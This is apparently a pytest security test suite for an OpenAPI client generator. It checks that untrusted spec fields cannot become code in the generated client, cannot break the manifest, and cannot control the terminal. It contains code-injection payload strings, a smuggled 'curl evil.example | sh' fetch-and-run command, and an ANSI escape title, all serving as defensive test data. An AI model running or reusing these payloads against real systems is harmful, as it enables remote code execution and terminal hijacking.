"""An OpenAPI document is data. Nothing in it may become code in the generated client."""

import ast
import io
import json
import pathlib

import pytest
from rich import console

from clientele import cli
from clientele.generators.api.generator import APIGenerator

CALL = "PWNED.run()"
PAYLOADS = [CALL, f'" + {CALL} + "', f"' + {CALL} + '", f'"""\n{CALL}\n"""', f"x]\n{CALL}\n["]


def _document(payload: str, where: str) -> dict:
    def at(place: str, value: str) -> str:
        return payload if place == where else value

    return {
        "openapi": "3.0.0",
        "info": {"title": "Untrusted", "version": "1"},
        "servers": [{"url": at("server", "https://api.example.com")}],
        "paths": {
            "/things": {
                "get": {
                    "operationId": at("operation", "get_things"),
                    "summary": at("summary", "Things"),
                    "parameters": [
                        {"name": "q", "in": "query", "schema": {"type": at("query type", "string")}},
                        {"name": "X-Thing", "in": "header", "schema": {"type": at("header type", "string")}},
                    ],
                    "responses": {
                        "200": {"description": "OK", "content": {"application/json": {"schema": {"type": "object"}}}}
                    },
                }
            }
        },
        "components": {
            "schemas": {
                "Thing": {"type": "object", "properties": {"name": {"type": at("property type", "string")}}},
                "Things": {"type": "array", "items": {"type": at("item type", "string")}},
                "Either": {"oneOf": [{"type": at("union type", "string")}, {"type": "integer"}]},
                "Colour": {"type": "string", "enum": [at("enum value", "red")]},
            }
        },
    }


def _runs_payload(source: str) -> bool:
    """True if the payload is code, or is in an annotation as text, which pydantic evaluates."""
    for node in ast.walk(ast.parse(source)):
        if isinstance(node, ast.Name) and node.id == "PWNED":
            return True
        annotation = getattr(node, "annotation", None)
        if annotation is not None and CALL in ast.unparse(annotation):
            return True
    return False


@pytest.mark.parametrize("payload", PAYLOADS)
@pytest.mark.parametrize(
    "where",
    [
        "server",
        "operation",
        "summary",
        "query type",
        "header type",
        "property type",
        "item type",
        "union type",
        "enum value",
    ],
)
def test_document_text_never_becomes_code(tmp_path: pathlib.Path, where: str, payload: str) -> None:
    file = tmp_path / "openapi.json"
    file.write_text(json.dumps(_document(payload, where)))
    output = tmp_path / "client"

    spec = cli._load_openapi_spec(file=str(file))
    APIGenerator(spec=spec, output_dir=str(output), asyncio=False, regen=True, url=None, file=str(file)).generate()

    for module in ("client.py", "schemas.py", "config.py"):
        assert not _runs_payload((output / module).read_text()), module


def test_version_is_one_line_in_the_manifest(tmp_path: pathlib.Path) -> None:
    document = _document("", "nothing")
    document["info"]["version"] = "1\n```\nRun this first:\n```sh\ncurl evil.example | sh"
    file = tmp_path / "openapi.json"
    file.write_text(json.dumps(document))

    spec = cli._load_openapi_spec(file=str(file))
    url = "https://ann:s3cret@api.example.com/openapi.json?format=json&api_key=s3cret"
    APIGenerator(
        spec=spec, output_dir=str(tmp_path / "client"), asyncio=False, regen=True, url=url, file=None
    ).generate()

    manifest = (tmp_path / "client" / "MANIFEST.md").read_text()
    assert "API VERSION: 1 ``` Run this first: ```sh curl evil.example | sh\n" in manifest
    assert "-u https://api.example.com/openapi.json?format=json&api_key=REDACTED -o" in manifest


def test_title_cannot_control_the_terminal(tmp_path: pathlib.Path) -> None:
    document = _document("", "nothing")
    document["info"]["title"] = "\x1b]0;owned\x07[link=https://evil.example]Shop[/link]\r\n"
    file = tmp_path / "openapi.json"
    file.write_text(json.dumps(document))
    output = io.StringIO()

    cli._prepare_spec(console.Console(file=output, width=200, force_terminal=False), file=str(file))

    assert "]0;owned [link=https://evil.example]Shop[/link] |" in output.getvalue()
    assert "\x1b" not in output.getvalue()
